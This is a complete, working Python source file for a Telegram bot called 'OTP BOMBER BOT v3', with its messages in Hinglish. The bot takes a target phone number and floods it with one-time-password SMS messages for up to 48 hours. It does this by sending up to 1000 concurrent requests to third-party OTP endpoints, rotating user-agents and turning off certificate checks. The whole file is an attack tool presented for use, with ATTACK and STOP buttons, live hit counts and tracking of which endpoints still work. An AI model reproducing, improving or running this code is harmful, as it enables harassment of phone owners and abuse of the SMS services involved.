#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
OTP BOMBER BOT v3 (Telegram) — fixed + hardened
Fixes vs v2:
  * worker crash fix: User-Agent per-request (session headers no longer mutated)
  * every worker has try/except -> a single bad endpoint can never kill a worker
  * safer default concurrency (300, max 1000) -> no OOM on small VPS / Termux
  * POST fallback tries JSON then form-encoded
  * crash.log + global exception handler -> real reason is logged, never silent
  * /diag command -> shows real HTTP codes so you can see what endpoints do
  * settings saved to config.json (survive restarts)

Env:
  BOT_TOKEN       telegram bot token (or put it in token.txt next to this file)
  ADMINS          comma separated telegram user ids allowed to use (optional)
  CONCURRENCY     concurrent requests (default 300)
  TIMEOUT         per request timeout seconds (default 8)
  DURATION_HOURS  default duration in HOURS (default 1)
"""
import asyncio
import html
import json
import os
import random
import re
import ssl
import sys
import time
import traceback
from urllib.parse import urlencode

try:
    import aiohttp
except ImportError:
    aiohttp = None

HERE = os.path.dirname(os.path.abspath(__file__))
EP_FILE = os.path.join(HERE, "endpoints.json")
HEALTH_FILE = os.path.join(HERE, "health.json")
CONFIG_FILE = os.path.join(HERE, "config.json")
LOG_FILE = os.path.join(HERE, "crash.log")

TOKEN = os.environ.get("BOT_TOKEN", "").strip()
if not TOKEN:
    try:
        TOKEN = open(os.path.join(HERE, "token.txt"), encoding="utf-8").read().strip()
    except Exception:
        pass

ADMINS = {x.strip() for x in os.environ.get("ADMINS", "").split(",") if x.strip()}

MAX_WORKERS = 1000

CONFIG = {
    "concurrency": max(1, min(MAX_WORKERS, int(os.environ.get("CONCURRENCY", "300")))),
    "timeout": float(os.environ.get("TIMEOUT", "8")),
    "hours": float(os.environ.get("DURATION_HOURS", "1")),
}


def load_config():
    try:
        with open(CONFIG_FILE, encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, dict):
            if str(data.get("concurrency", "")).isdigit():
                CONFIG["concurrency"] = max(1, min(MAX_WORKERS, int(data["concurrency"])))
            if data.get("timeout"):
                CONFIG["timeout"] = max(1.0, float(data["timeout"]))
            if data.get("hours"):
                CONFIG["hours"] = max(0.01, float(data["hours"]))
    except Exception:
        pass


def save_config():
    try:
        with open(CONFIG_FILE, "w", encoding="utf-8") as f:
            json.dump(CONFIG, f)
    except Exception:
        pass


def log_exc(where):
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"\n[{time.strftime('%Y-%m-%d %H:%M:%S')}] {where}\n")
            f.write(traceback.format_exc())
    except Exception:
        pass


API = "https://api.telegram.org/bot" + TOKEN

PARAM_KEYS = ("phone", "mobile", "number", "phoneNumber", "phone_number",
              "msisdn", "username", "user", "tel")

UAS = [
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0 Safari/537.36",
    "okhttp/4.9.3",
]

ENDPOINTS = []
JOB = {"running": False, "stop": False}
AWAIT = {}  # chat_id -> "number"

PROGRESS_EVERY = 30


# ---------------------------------------------------------------- helpers

def load_endpoints():
    global ENDPOINTS
    if not os.path.exists(EP_FILE):
        raise FileNotFoundError(f"endpoints.json not found next to main.py ({EP_FILE})")
    with open(EP_FILE, "r", encoding="utf-8") as f:
        eps = json.load(f)
    eps = [u for u in eps if isinstance(u, str) and u.startswith("http")]
    if not eps:
        raise ValueError("endpoints.json is empty / has no http urls")
    try:
        with open(HEALTH_FILE, "r", encoding="utf-8") as f:
            good = set(json.load(f))
        eps.sort(key=lambda u: 0 if u in good else 1)
    except Exception:
        pass
    ENDPOINTS = eps
    return eps


def save_health(ok_urls):
    try:
        prev = set()
        if os.path.exists(HEALTH_FILE):
            prev = set(json.load(open(HEALTH_FILE, encoding="utf-8")))
        prev |= set(ok_urls)
        json.dump(sorted(prev)[-5000:], open(HEALTH_FILE, "w", encoding="utf-8"))
    except Exception:
        pass


def build_get_url(ep, number):
    if "{phone}" in ep:
        return ep.replace("{phone}", number)
    if ep.endswith("="):
        return ep + number
    m = re.search(r"=([A-Za-z])$", ep)
    if m:
        return ep[:-1] + number
    q = urlencode({k: number for k in PARAM_KEYS})
    return ep + ("&" if "?" in ep else "?") + q


def make_ssl():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


def fmt_dur(sec):
    sec = max(0, int(sec))
    h, r = divmod(sec, 3600)
    m, s = divmod(r, 60)
    if h:
        return f"{h}h {m:02d}m"
    if m:
        return f"{m}m {s:02d}s"
    return f"{s}s"


def fmt_hours(h):
    if h < 1:
        return f"{int(round(h * 60))} min"
    if abs(h - int(h)) < 1e-9:
        return f"{int(h)} ghante"
    return f"{h:g} ghante"


def parse_hours(raw):
    raw = (raw or "").strip().lower()
    if not raw:
        return None
    if raw.endswith("m") or raw.endswith("min"):
        num = raw.rstrip("min").strip()
        try:
            return max(0.01, float(num) / 60.0)
        except Exception:
            return None
    if raw.endswith("h") or raw.endswith("hr") or raw.endswith("hour"):
        num = raw.rstrip("hours").strip()
        try:
            return max(0.01, float(num))
        except Exception:
            return None
    try:
        return max(0.01, float(raw))
    except Exception:
        return None


async def _req(session, method, url, ua, json_body=None, form_body=None):
    headers = {"User-Agent": ua}
    data = None
    if form_body is not None:
        data = form_body
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        async with session.request(method, url, json=json_body, data=data,
                                   headers=headers, allow_redirects=True) as r:
            try:
                await r.content.read(2048)
            except Exception:
                pass
            return r.status
    except asyncio.CancelledError:
        raise
    except Exception:
        return None


async def fire(session, idx, ep, number, st, ua):
    """One endpoint -> GET, then POST json, then POST form."""
    url = build_get_url(ep, number)
    status = await _req(session, "GET", url, ua)
    st["sent"] += 1
    code = status if status else 0
    st["codes"][code] = st["codes"].get(code, 0) + 1
    if status is not None and 200 <= status < 400:
        st["hit"] += 1
        st["ok"].add(idx)
        return

    body = {k: number for k in PARAM_KEYS}
    target = url if "{phone}" in ep else ep
    status = await _req(session, "POST", target, ua, json_body=body)
    st["sent"] += 1
    code = status if status else 0
    st["codes"][code] = st["codes"].get(code, 0) + 1
    if status is not None and 200 <= status < 400:
        st["hit"] += 1
        st["ok"].add(idx)
        return

    status = await _req(session, "POST", target, ua,
                        form_body={"phone": number, "mobile": number, "number": number})
    st["sent"] += 1
    code = status if status else 0
    st["codes"][code] = st["codes"].get(code, 0) + 1
    if status is not None and 200 <= status < 400:
        st["hit"] += 1
        st["ok"].add(idx)


# ---------------------------------------------------------------- telegram

async def tg(session, method, **params):
    async with session.post(f"{API}/{method}", json=params,
                            timeout=aiohttp.ClientTimeout(total=60)) as r:
        return await r.json(content_type=None)


async def send(session, chat_id, text, keyboard=None):
    try:
        params = dict(chat_id=chat_id, text=text, parse_mode="HTML",
                      disable_web_page_preview=True)
        if keyboard:
            params["reply_markup"] = keyboard
        await tg(session, "sendMessage", **params)
    except Exception:
        pass


async def edit(session, chat_id, message_id, text, keyboard=None):
    try:
        params = dict(chat_id=chat_id, message_id=message_id, text=text,
                      parse_mode="HTML", disable_web_page_preview=True)
        if keyboard is not None:
            params["reply_markup"] = keyboard
        await tg(session, "editMessageText", **params)
    except Exception:
        pass


# ---------------------------------------------------------------- keyboards

def btn(text, data):
    return {"text": text, "callback_data": data}


def main_keyboard():
    return {"inline_keyboard": [
        [btn("🚀  ATTACK", "attack"), btn("🛑  STOP", "stop")],
        [btn("📊  STATUS", "status"), btn("⏱  TIME", "time_menu")],
        [btn("⚙️  SETTINGS", "settings"), btn("📖  HELP", "help")],
        [btn("❌  CLOSE", "close")],
    ]}


def time_keyboard():
    h = CONFIG["hours"]
    def mark(val, label):
        return btn(("✅ " if abs(h - val) < 1e-9 else "") + label, f"time:{val}")
    return {"inline_keyboard": [
        [mark(0.5, "30m"), mark(1, "1h"), mark(2, "2h"), mark(4, "4h")],
        [mark(8, "8h"), mark(12, "12h"), mark(24, "24h")],
        [btn("🔙  BACK", "menu")],
    ]}


def settings_keyboard():
    c = CONFIG["concurrency"]
    t = CONFIG["timeout"]
    def wbtn(val):
        return btn(("✅ " if c == val else "") + f"{val}", f"workers:{val}")
    def tbtn(val):
        return btn(("✅ " if abs(t - val) < 1e-9 else "") + f"{val:g}s", f"timeout:{val}")
    return {"inline_keyboard": [
        [wbtn(150), wbtn(300), wbtn(500), wbtn(800)],
        [tbtn(4), tbtn(6), tbtn(10), tbtn(15)],
        [btn("🔙  BACK", "menu")],
    ]}


def back_keyboard():
    return {"inline_keyboard": [[btn("🔙  BACK", "menu")]]}


# ---------------------------------------------------------------- texts

def welcome_text():
    return (
        "<b>╔══════════════════════════╗\n"
        "   💣  OTP BOMBER ・ PRO  ⚡\n"
        "╚══════════════════════════╝</b>\n\n"
        f"📡  <b>Endpoints</b>  ·  <code>{len(ENDPOINTS)}</code>\n"
        f"⚡  <b>Workers</b>    ·  <code>{CONFIG['concurrency']}</code>\n"
        f"⏱  <b>Time</b>       ·  <code>{fmt_hours(CONFIG['hours'])}</code>\n"
        f"🛡  <b>Timeout</b>    ·  <code>{CONFIG['timeout']:g}s</code>\n\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "📱  <i>Number bhejo ya niche button dabao</i>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "☞  <code>/bomb 919876543210 2</code>  <i>(2 = ghante)</i>"
    )


def help_text():
    return (
        "<b>╔══════════ 📖  HELP ══════════╗</b>\n\n"
        "<b>🚀  ATTACK</b>\n"
        "  · Number bhejo: <code>919876543210</code>\n"
        "  · Ya: <code>/bomb 919876543210 2</code>\n"
        "    <i>(2 = ghante · 0.5 = 30 min)</i>\n\n"
        "<b>🛑  STOP</b>\n"
        "  · <code>/stop</code>\n\n"
        "<b>📊  STATUS</b>\n"
        "  · <code>/status</code>\n\n"
        "<b>🩺  DIAG</b>\n"
        "  · <code>/diag</code> — 5 endpoint test, asli HTTP code dikhata hai\n\n"
        "<b>⏱  TIME</b>\n"
        "  · <code>/time 2</code> — 2 ghante set\n"
        "  · Button: 30m / 1h / 2h / 4h / 8h / 12h / 24h\n\n"
        "<b>⚙️  SETTINGS</b>\n"
        "  · <code>/workers 300</code>  <i>(max 1000)</i>\n"
        "  · <code>/timeout 8</code>\n\n"
        "<b>╚═════════════════════════════╝</b>"
    )


def time_text():
    return (
        "<b>⏱  TIME SELECTOR</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Current: <b>{fmt_hours(CONFIG['hours'])}</b>\n\n"
        "<i>Neeche se duration chuno:</i>"
    )


def settings_text():
    return (
        "<b>⚙️  SETTINGS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡  Workers : <b>{CONFIG['concurrency']}</b>\n"
        f"🛡  Timeout : <b>{CONFIG['timeout']:g}s</b>\n"
        f"⏱  Time    : <b>{fmt_hours(CONFIG['hours'])}</b>\n\n"
        "<i>Value change karne ke liye button dabao:</i>"
    )


def attack_prompt_text():
    return (
        "<b>📱  NUMBER BHEJO</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "Country code ke sath, jaise:\n"
        "<code>919876543210</code>\n\n"
        f"⏱  Duration: <b>{fmt_hours(CONFIG['hours'])}</b>\n"
        f"⚡  Workers: <b>{CONFIG['concurrency']}</b>"
    )


def codes_text(st):
    codes = st.get("codes") or {}
    top = sorted(codes.items(), key=lambda kv: -kv[1])[:5]
    parts = []
    for c, n in top:
        name = "net-fail" if c == 0 else str(c)
        parts.append(f"{name}×{n}")
    return " · ".join(parts) if parts else "—"


# ---------------------------------------------------------------- attack

async def run_bomb(session, chat_id, number, secs):
    st = {"sent": 0, "hit": 0, "ok": set(), "codes": {}}
    t0 = time.time()
    deadline = t0 + secs
    JOB.update(running=True, stop=False, st=st, number=number,
               t0=t0, secs=secs, chat=chat_id)

    n = len(ENDPOINTS)
    if n == 0:
        JOB["running"] = False
        await send(session, chat_id, "❌  <b>endpoints.json empty / missing.</b>",
                   main_keyboard())
        return

    conc = max(1, min(MAX_WORKERS, int(CONFIG["concurrency"])))
    await send(session, chat_id,
               "<b>╔════════ 🚀  LAUNCH ════════╗</b>\n\n"
               f"📱  <b>Number</b>      : <code>{html.escape(number)}</code>\n"
               f"📡  <b>Endpoints</b>   : <code>{n}</code>\n"
               f"⚡  <b>Workers</b>     : <code>{conc}</code>\n"
               f"⏱  <b>Duration</b>    : <code>{fmt_dur(secs)}</code>\n\n"
               "<b>╚════════════════════════════╝</b>",
               main_keyboard())

    try:
        connector = aiohttp.TCPConnector(limit=conc, limit_per_host=0,
                                         ssl=make_ssl(), force_close=False,
                                         enable_cleanup_closed=True,
                                         ttl_dns_cache=300)
        timeout = aiohttp.ClientTimeout(total=CONFIG["timeout"],
                                        connect=min(5.0, CONFIG["timeout"]))
        idx = {"i": 0}

        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as s:
            async def worker():
                while not JOB["stop"] and time.time() < deadline:
                    i = idx["i"]
                    idx["i"] = i + 1
                    ep = ENDPOINTS[i % n]
                    ua = UAS[(i + random.randint(0, 32)) % len(UAS)]
                    try:
                        await fire(s, i % n, ep, number, st, ua)
                    except asyncio.CancelledError:
                        raise
                    except Exception:
                        st["err"] = st.get("err", 0) + 1

            workers = [asyncio.create_task(worker()) for _ in range(conc)]

            while not JOB["stop"] and time.time() < deadline:
                await asyncio.sleep(min(PROGRESS_EVERY,
                                        max(1, int(deadline - time.time()))))
                if JOB["stop"] or time.time() >= deadline:
                    break
                el = int(time.time() - t0)
                await send(session, chat_id,
                           f"⚡  <b>LIVE</b>  ·  <code>{fmt_dur(el)}</code> / "
                           f"<code>{fmt_dur(secs)}</code>\n"
                           f"━━━━━━━━━━━━━━━━━━━━━━\n"
                           f"📨  Sent  : <b>{st['sent']}</b>\n"
                           f"✅  Hit   : <b>{st['hit']}</b>\n"
                           f"🟢  Alive : <b>{len(st['ok'])}</b>\n"
                           f"🚄  Speed : <b>{int(st['sent'] / max(el, 1))}/s</b>\n"
                           f"📊  Codes : <code>{codes_text(st)}</code>",
                           main_keyboard())

            JOB["stop"] = True
            for w in workers:
                w.cancel()
            await asyncio.gather(*workers, return_exceptions=True)
    except Exception:
        log_exc("run_bomb")
        JOB["running"] = False
        await send(session, chat_id,
                   "❌  <b>Attack me error aaya</b>\n<i>crash.log me detail likhi hai.</i>",
                   main_keyboard())
        return

    el = int(time.time() - t0)
    hit_urls = [ENDPOINTS[i] for i in st["ok"] if 0 <= i < n]
    save_health(hit_urls)
    JOB["running"] = False

    await send(session, chat_id,
               "<b>╔════════ ✅  FINISHED ════════╗</b>\n\n"
               f"📱  <b>Number</b>    : <code>{html.escape(number)}</code>\n"
               f"⏱  <b>Time</b>      : <code>{fmt_dur(el)}</code>\n"
               f"📨  <b>Sent</b>      : <code>{st['sent']}</code>\n"
               f"✅  <b>Hits</b>      : <code>{st['hit']}</code>\n"
               f"🟢  <b>Alive</b>     : <code>{len(st['ok'])}</code>\n"
               f"🚄  <b>Speed</b>     : <code>{int(st['sent'] / max(el, 1))}/s</code>\n"
               f"📊  <b>Codes</b>     : <code>{codes_text(st)}</code>\n\n"
               "<b>╚═════════════════════════════╝</b>",
               main_keyboard())


async def do_diag(session, chat):
    """Hit first 5 endpoints once with a dummy number and show real HTTP codes."""
    n = len(ENDPOINTS)
    if n == 0:
        await send(session, chat, "❌  <b>endpoints.json empty.</b>")
        return
    lines = ["<b>🩺  DIAG</b> — 5 endpoints test", "━━━━━━━━━━━━━━━━━━━━━━"]
    conn = aiohttp.TCPConnector(ssl=make_ssl(), force_close=True)
    async with aiohttp.ClientSession(connector=conn,
                                     timeout=aiohttp.ClientTimeout(total=10)) as s:
        for i in range(min(5, n)):
            ep = ENDPOINTS[i]
            url = build_get_url(ep, "919999999999")
            code = await _req(s, "GET", url, UAS[0])
            host = re.sub(r"^https?://", "", ep).split("/")[0]
            lines.append(f"{i + 1}. <code>{html.escape(host)}</code> → "
                         f"<code>{code if code else 'net-fail'}</code>")
    lines.append("")
    lines.append("<i>200 = page khul gaya (OTP send hua ya nahi, ye server pe depend karta hai)</i>")
    await send(session, chat, "\n".join(lines), main_keyboard())


# ---------------------------------------------------------------- handlers

async def start_attack(session, chat, number):
    if JOB["running"]:
        await send(session, chat,
                   "⚠️  <b>Ek attack chal raha hai</b> — pehle <code>/stop</code> dabao.",
                   main_keyboard())
        return
    secs = int(CONFIG["hours"] * 3600)
    secs = max(30, min(secs, 48 * 3600))
    asyncio.create_task(run_bomb(session, chat, number, secs))


async def handle_callback(session, chat, data, message_id):
    if not chat:
        return
    AWAIT.pop(chat, None)

    if data == "menu":
        await edit(session, chat, message_id, welcome_text(), main_keyboard())
        return

    if data == "attack":
        AWAIT[chat] = "number"
        await edit(session, chat, message_id, attack_prompt_text(), back_keyboard())
        return

    if data == "stop":
        if JOB["running"]:
            JOB["stop"] = True
            await edit(session, chat, message_id,
                       "🛑  <b>STOP signal bheja</b>\n<i>Attack band ho raha hai…</i>",
                       back_keyboard())
        else:
            await edit(session, chat, message_id,
                       "💤  <b>Koi attack nahi chal raha.</b>", main_keyboard())
        return

    if data == "status":
        if JOB["running"]:
            el = int(time.time() - JOB["t0"])
            st = JOB["st"]
            await edit(session, chat, message_id,
                       "<b>⏳  RUNNING</b>\n"
                       "━━━━━━━━━━━━━━━━━━━━━━\n"
                       f"📱  <code>{html.escape(JOB['number'])}</code>\n"
                       f"⏱  <code>{fmt_dur(el)}</code> / <code>{fmt_dur(JOB['secs'])}</code>\n"
                       f"📨  Sent  : <b>{st['sent']}</b>\n"
                       f"✅  Hit   : <b>{st['hit']}</b>\n"
                       f"🟢  Alive : <b>{len(st['ok'])}</b>\n"
                       f"📊  Codes : <code>{codes_text(st)}</code>",
                       main_keyboard())
        else:
            await edit(session, chat, message_id,
                       "💤  <b>IDLE</b>\n<i>Number bhejo attack shuru karne ke liye.</i>",
                       main_keyboard())
        return

    if data == "time_menu":
        await edit(session, chat, message_id, time_text(), time_keyboard())
        return

    if data.startswith("time:"):
        try:
            CONFIG["hours"] = float(data.split(":", 1)[1])
            save_config()
        except Exception:
            pass
        await edit(session, chat, message_id,
                   f"✅  <b>Time set:</b> <code>{fmt_hours(CONFIG['hours'])}</code>\n\n"
                   + welcome_text(), main_keyboard())
        return

    if data == "settings":
        await edit(session, chat, message_id, settings_text(), settings_keyboard())
        return

    if data.startswith("workers:"):
        try:
            CONFIG["concurrency"] = max(1, min(MAX_WORKERS, int(data.split(":", 1)[1])))
            save_config()
        except Exception:
            pass
        await edit(session, chat, message_id, settings_text(), settings_keyboard())
        return

    if data.startswith("timeout:"):
        try:
            CONFIG["timeout"] = float(data.split(":", 1)[1])
            save_config()
        except Exception:
            pass
        await edit(session, chat, message_id, settings_text(), settings_keyboard())
        return

    if data == "help":
        await edit(session, chat, message_id, help_text(), back_keyboard())
        return

    if data == "close":
        await edit(session, chat, message_id, welcome_text(), {"inline_keyboard": []})
        return


async def on_update(session, upd):
    cq = upd.get("callback_query")
    if cq:
        user = (cq.get("from") or {}).get("id")
        if ADMINS and str(user) not in ADMINS:
            return
        chat = ((cq.get("message") or {}).get("chat") or {}).get("id")
        message_id = (cq.get("message") or {}).get("message_id")
        try:
            await tg(session, "answerCallbackQuery", callback_query_id=cq["id"])
        except Exception:
            pass
        await handle_callback(session, chat, cq.get("data", ""), message_id)
        return

    msg = upd.get("message") or upd.get("edited_message") or {}
    chat = (msg.get("chat") or {}).get("id")
    text = (msg.get("text") or "").strip()
    user = (msg.get("from") or {}).get("id")
    if not chat or not text:
        return
    if ADMINS and str(user) not in ADMINS:
        return

    low = text.lower()

    if low.startswith("/start") or low.startswith("/menu"):
        AWAIT.pop(chat, None)
        await send(session, chat, welcome_text(), main_keyboard())
        return

    if low.startswith("/help"):
        await send(session, chat, help_text(), main_keyboard())
        return

    if low.startswith("/diag"):
        await do_diag(session, chat)
        return

    if low.startswith("/stop"):
        if JOB["running"]:
            JOB["stop"] = True
            await send(session, chat, "🛑  <b>Stop signal bheja</b> — attack band ho raha hai.")
        else:
            await send(session, chat, "💤  <b>Koi attack nahi chal raha.</b>")
        return

    if low.startswith("/status"):
        if JOB["running"]:
            el = int(time.time() - JOB["t0"])
            st = JOB["st"]
            await send(session, chat,
                       "<b>⏳  RUNNING</b>\n"
                       f"📱  <code>{html.escape(JOB['number'])}</code>\n"
                       f"⏱  <code>{fmt_dur(el)}</code> / <code>{fmt_dur(JOB['secs'])}</code>\n"
                       f"📨  Sent: <b>{st['sent']}</b>  ·  ✅ Hit: <b>{st['hit']}</b>  "
                       f"·  🟢 Alive: <b>{len(st['ok'])}</b>\n"
                       f"📊  Codes: <code>{codes_text(st)}</code>",
                       main_keyboard())
        else:
            await send(session, chat, "💤  <b>IDLE</b> — number bhejo attack start karne ke liye.",
                       main_keyboard())
        return

    if low.startswith("/time"):
        parts = text.split(maxsplit=1)
        if len(parts) > 1:
            h = parse_hours(parts[1])
            if h is None:
                await send(session, chat, "❌  <b>Format:</b> <code>/time 2</code>  <i>(2 ghante)</i>")
                return
            CONFIG["hours"] = max(0.01, min(48.0, h))
            save_config()
        await send(session, chat,
                   f"⏱  <b>Time set:</b> <code>{fmt_hours(CONFIG['hours'])}</code>",
                   time_keyboard())
        return

    if low.startswith("/workers"):
        parts = text.split()
        if len(parts) > 1 and parts[1].isdigit():
            CONFIG["concurrency"] = max(1, min(MAX_WORKERS, int(parts[1])))
            save_config()
            await send(session, chat,
                       f"⚡  <b>Workers set:</b> <code>{CONFIG['concurrency']}</code>",
                       settings_keyboard())
        else:
            await send(session, chat, f"❌  <b>Format:</b> <code>/workers 300</code>  <i>(max {MAX_WORKERS})</i>")
        return

    if low.startswith("/timeout"):
        parts = text.split()
        if len(parts) > 1:
            try:
                CONFIG["timeout"] = max(1.0, float(parts[1]))
                save_config()
                await send(session, chat,
                           f"🛡  <b>Timeout set:</b> <code>{CONFIG['timeout']:g}s</code>",
                           settings_keyboard())
                return
            except Exception:
                pass
        await send(session, chat, "❌  <b>Format:</b> <code>/timeout 8</code>")
        return

    number = None
    if low.startswith("/bomb"):
        parts = text.split()
        if len(parts) < 2:
            await send(session, chat,
                       "❌  <b>Format:</b> <code>/bomb 919876543210 2</code>  "
                       "<i>(2 = ghante)</i>")
            return
        number = re.sub(r"\D", "", parts[1])
        if len(parts) > 2:
            h = parse_hours(parts[2])
            if h is not None:
                CONFIG["hours"] = max(0.01, min(48.0, h))
                save_config()
    elif re.fullmatch(r"[\d\s+\-()]{8,20}", text) or AWAIT.get(chat) == "number":
        number = re.sub(r"\D", "", text)

    if number is not None:
        AWAIT.pop(chat, None)
        if not (8 <= len(number) <= 15):
            await send(session, chat,
                       "❌  <b>Number galat hai</b>\nCountry code ke sath bhej: "
                       "<code>919876543210</code>")
            return
        await start_attack(session, chat, number)
        return

    await send(session, chat, "📱  Number bhej ya niche button dabao:", main_keyboard())


async def main():
    if aiohttp is None:
        print("aiohttp missing: pip install aiohttp")
        return
    if not TOKEN:
        print("BOT_TOKEN missing (env BOT_TOKEN or token.txt)")
        return

    loop = asyncio.get_running_loop()

    def _loop_exc(loop_, ctx):
        try:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write(f"\n[{time.strftime('%Y-%m-%d %H:%M:%S')}] loop-exc {ctx.get('message')}\n")
                f.write("".join(traceback.format_exception(
                    ctx.get("exception")) if ctx.get("exception") else ""))
        except Exception:
            pass

    loop.set_exception_handler(_loop_exc)

    load_config()
    eps = load_endpoints()
    print(f"endpoints: {len(eps)} | workers: {CONFIG['concurrency']} | "
          f"hours: {CONFIG['hours']}", flush=True)

    async with aiohttp.ClientSession() as session:
        try:
            me = await tg(session, "getMe")
            res = me.get("result") or {}
            print("bot:", res.get("username"), flush=True)
            if not me.get("ok"):
                print("getMe failed:", me)
                return
        except Exception as e:
            print("getMe failed:", e, flush=True)
            log_exc("getMe")
            return
        offset = 0
        while True:
            try:
                res = await tg(session, "getUpdates", offset=offset, timeout=25)
                for u in res.get("result", []):
                    offset = u["update_id"] + 1
                    try:
                        await on_update(session, u)
                    except Exception:
                        log_exc("on_update")
            except asyncio.CancelledError:
                raise
            except Exception:
                log_exc("poll")
                await asyncio.sleep(2)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
    except Exception:
        log_exc("fatal")
        raise
